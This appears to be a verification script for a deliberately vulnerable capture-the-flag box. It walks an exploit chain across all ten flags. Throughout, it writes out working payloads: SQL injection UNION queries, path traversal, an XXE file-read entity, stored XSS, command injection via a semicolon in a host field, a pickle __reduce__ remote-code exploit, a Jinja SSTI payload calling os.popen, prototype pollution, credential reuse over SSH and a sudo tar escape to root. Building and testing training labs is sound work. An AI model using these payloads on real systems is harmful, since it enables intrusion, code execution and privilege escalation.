#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2216
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
SVC_PASSWORD="Rewrite2025!"
ADMIN_TOKEN="platform-rewrite-admin-review-7c31"
INTERNAL_TOKEN="platform-ctrl-plane-ae77d1"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }
SCP() { scp -i "$KEY" -P "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'palimpsest-legendary-platformrewrite:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flag 1: info disclosure (archive draft) + IDOR + CORS misconfig + SSRF (/api/account/2 -> webhook -> internal control-plane) =="
HINT=$(SSH "curl -s http://localhost:5000/archive/platform_rewrite_notes_draft.txt")
echo "$HINT" | grep -q "account id 2" || { echo "info-disclosure hint missing expected content" >&2; exit 1; }
CORS_HEADERS=$(SSH "curl -s -D - -o /dev/null -H 'Origin: https://evil-flag1.example' http://localhost:5000/api/account/2")
echo "$CORS_HEADERS" | grep -qi 'access-control-allow-origin: https://evil-flag1.example' || { echo "Origin not reflected -- CORS bug not present as designed!" >&2; exit 1; }
echo "$CORS_HEADERS" | grep -qi 'access-control-allow-credentials: true' || { echo "Credentials not allowed -- CORS bug not present as designed!" >&2; exit 1; }
ACCOUNT_BODY=$(SSH "curl -s -H 'Origin: https://evil-flag1.example' http://localhost:5000/api/account/2")
echo "$ACCOUNT_BODY" | grep -q "$INTERNAL_TOKEN" || { echo "internal token not leaked via IDOR -- chain not present as designed!" >&2; exit 1; }
F1=$(SSH "curl -s -X POST http://localhost:5000/webhooks/verify -H 'Content-Type: application/json' -d '{\"url\":\"http://127.0.0.1:8600/internal/platform-status?auth=$INTERNAL_TOKEN\"}'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 1 "$F1"

echo "== Flag 2: SQLi UNION leak of a disguised-upload path -> path traversal download (primary route) =="
ENCODED_PAYLOAD=$(python3 -c "import urllib.parse; print(urllib.parse.quote(\"zzz' UNION SELECT 999, path, path FROM platform_exports WHERE id=601-- \"))")
LEAKED_PATH=$(SSH "curl -s 'http://localhost:5000/search-exports?q=$ENCODED_PAYLOAD'" | grep -oE '#999 -- [^<]+' | sed 's/#999 -- //')
ENCODED_FILE=$(python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$LEAKED_PATH")
F2=$(SSH "curl -s 'http://localhost:5000/download?file=$ENCODED_FILE'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 2 "$F2"

echo "== Flag 2 (alt route): XXE -- bulk catalog resync resolves a local-file external entity to the SAME flag =="
XXE_B64=$(printf '%s' '<?xml version="1.0"?>
<!DOCTYPE catalog [
  <!ENTITY xxe SYSTEM "file:///app/data/.rewrite/legacy_secrets.txt">
]>
<catalog><product><name>&xxe;</name></product></catalog>' | base64 -w0)
SSH "echo $XXE_B64 | base64 -d > /tmp/xxe_payload.xml && curl -s -F 'catalog=@/tmp/xxe_payload.xml;type=text/xml' http://localhost:5000/catalog/resync" > /tmp/xxe_resp.$$.json
F2_ALT=$(grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/xxe_resp.$$.json)
rm -f /tmp/xxe_resp.$$.json
[ "$F2_ALT" = "$F2" ] || { echo "XXE alt route produced a different value than the primary SQLi/traversal route!" >&2; exit 1; }
echo "flag 2 alt route (XXE): OK, matches ($F2_ALT)"

echo "== Flag 3: business logic (credits) -> CSRF/clickjacking-gated verify -> stored XSS -> bot exfil (primary route) =="
SSH "curl -s -X POST http://localhost:5000/platform/credits-adjust -H 'Content-Type: application/json' -d '{\"seller_id\":1,\"items\":[{\"price\":10,\"qty\":1}]}'" >/dev/null
HEADERS3=$(SSH "curl -sI 'http://localhost:5000/admin/verify-seller' --cookie 'admin_token=$ADMIN_TOKEN'")
if echo "$HEADERS3" | grep -qi 'x-frame-options\|content-security-policy'; then
    echo "Anti-framing header present on /admin/verify-seller -- box is not vulnerable as designed!" >&2
    exit 1
fi
SSH "curl -s 'http://localhost:5000/admin/verify-seller?seller_id=1' --cookie 'admin_token=$ADMIN_TOKEN'" >/dev/null
SSH "curl -s -X POST http://localhost:5000/product/1/review --data-urlencode 'author=attacker' --data-urlencode 'body=<script>document.getElementById(\"exfil-slot\").textContent = document.getElementById(\"admin-secret\").textContent;</script>'" >/dev/null
SSH "curl -s -X POST http://localhost:5000/admin/run-review-bot --cookie 'admin_token=$ADMIN_TOKEN' --data 'product_id=1'" >/dev/null
sleep 2
F3=$(SSH "curl -s http://localhost:5000/admin/bot-result --cookie 'admin_token=$ADMIN_TOKEN'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 3 "$F3"

echo "== Flag 3 (alt route): OS command injection -- unsanitized host in the supplier ping diagnostic, same flag =="
F3_ALT=$(SSH "curl -s -X POST http://localhost:5000/diagnostics/ping-supplier -H 'Content-Type: application/json' -d '{\"host\":\"127.0.0.1; cat /app/data/.rewrite/cmdinj_secret.txt\"}'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
[ "$F3_ALT" = "$F3" ] || { echo "Command-injection alt route produced a different value than the primary XSS/bot route!" >&2; exit 1; }
echo "flag 3 alt route (command injection): OK, matches ($F3_ALT)"

echo "== Flag 4: insecure deserialization -- unrestricted pickle.loads() in the 'restore saved cart' feature =="
CART_JSON=$(mktemp)
python3 -c "
import pickle, base64, subprocess, json
class Exploit:
    def __reduce__(self):
        return (subprocess.check_output, (['cat', '/app/data/.rewrite/cart_restore_secret.txt'],))
blob = base64.b64encode(pickle.dumps(Exploit())).decode()
print(json.dumps({'cart_blob': blob}))
" > "$CART_JSON"
SCP "$CART_JSON" "$HOST:/tmp/cart_blob.json"
F4=$(SSH "curl -s -X POST http://localhost:5000/cart/restore -H 'Content-Type: application/json' --data @/tmp/cart_blob.json" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
rm -f "$CART_JSON"
check 4 "$F4"

echo "== Flag 5: SSTI -- unsandboxed render_template_string() in the seller email-template preview =="
SSTI_JSON=$(mktemp)
python3 -c "
import json
payload = '{{ self.__init__.__globals__.__builtins__.__import__(\"os\").popen(\"cat /app/data/.rewrite/ssti_secret.txt\").read() }}'
print(json.dumps({'template': payload}))
" > "$SSTI_JSON"
SCP "$SSTI_JSON" "$HOST:/tmp/ssti_payload.json"
F5=$(SSH "curl -s -X POST http://localhost:5000/seller/1/email-template/preview -H 'Content-Type: application/json' --data @/tmp/ssti_payload.json" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
rm -f "$SSTI_JSON"
check 5 "$F5"

echo "== Flag 6: Python-native prototype pollution -- unguarded recursive merge poisons a shared defaults object =="
SSH "curl -s -X POST http://localhost:5000/account/42/preferences -H 'Content-Type: application/json' -d '{\"settings\":{\"__proto__\":{\"is_admin\":true}}}'" >/dev/null
F6=$(SSH "curl -s http://localhost:5000/account/918273/dashboard" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 6 "$F6"

echo "== Flag 7-8: SSH foothold with the leaked 'sync_svc' credential =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sync_svc@localhost cat user.txt")
check 7 "$F7"
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sync_svc@localhost cat notes.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 8 "$F8"

echo "== Flag 9: root-only log, read via the 'tar' GTFOBins escape =="
F9=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sync_svc@localhost 'sudo tar cf - /var/log/palimpsest_ops.log | tar xO'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 9 "$F9"

echo "== Flag 10: root.txt via the same escape =="
F10=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sync_svc@localhost 'sudo tar cf - /root/root.txt | tar xO'")
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
